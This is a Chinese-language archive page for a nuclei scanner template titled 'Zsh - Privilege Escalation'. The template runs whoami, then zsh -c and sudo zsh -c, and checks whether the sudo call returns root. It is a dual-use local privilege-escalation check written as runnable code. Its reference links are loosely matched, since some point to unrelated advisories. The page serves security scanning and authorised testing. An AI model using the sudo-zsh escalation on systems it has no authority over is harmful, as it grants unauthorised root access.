---
title: 'privesc-zsh: Zsh - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Zsh
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-zsh.yaml
biupoc_url: https://poc.biu.life/ti/xRW0nvyO-eNJliKWsNzP5H6qa4CWIKKtcNBPQd5LQ63fqurnccWz2HRnTYVc6haXG2hPQqyyamt9CmIB54Y
references:
- https://hoop.dev/blog/privilege-escalation-risks-in-zsh
- https://security.gentoo.org/glsa/202003-55
- https://mygit.osfipin.com/release/139076779
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-zsh.yaml
- https://scriptingosx.com/2024/03/zsh-scripts-and-root-escalations/
- https://bugzilla.redhat.com/show_bug.cgi?id=CVE-2014-10070
---

# privesc-zsh: Zsh - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xRW0nvyO-eNJliKWsNzP5H6qa4CWIKKtcNBPQd5LQ63fqurnccWz2HRnTYVc6haXG2hPQqyyamt9CmIB54Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Zsh
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

zsh is a powerful and feature-rich shell for Unix-like operating systems. It offers advanced interactive features, extensive customization options, and robust scripting capabilities

## PoC

```yaml
id: privesc-zsh

info:
  name: Zsh - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    zsh is a powerful and feature-rich shell for Unix-like operating systems. It offers advanced interactive features, extensive customization options, and robust scripting capabilities
  reference:
    - https://gtfobins.github.io/gtfobins/zsh/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,zsh,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      zsh -c 'whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo zsh -c 'whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022050b480effa61cca87a448d9d596f99f0c967326e7d6e05c490d3fed4ba6c7c350221009d82105b746db8f33a423aebcf70f709f515494353e8662ccda633968de1c3e2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-zsh-zsh-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-zsh-zsh-privilege-escalation.yaml)


## 参考链接

- https://hoop.dev/blog/privilege-escalation-risks-in-zsh
- https://security.gentoo.org/glsa/202003-55
- https://mygit.osfipin.com/release/139076779
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-zsh.yaml
- https://scriptingosx.com/2024/03/zsh-scripts-and-root-escalations/
- https://bugzilla.redhat.com/show_bug.cgi?id=CVE-2014-10070
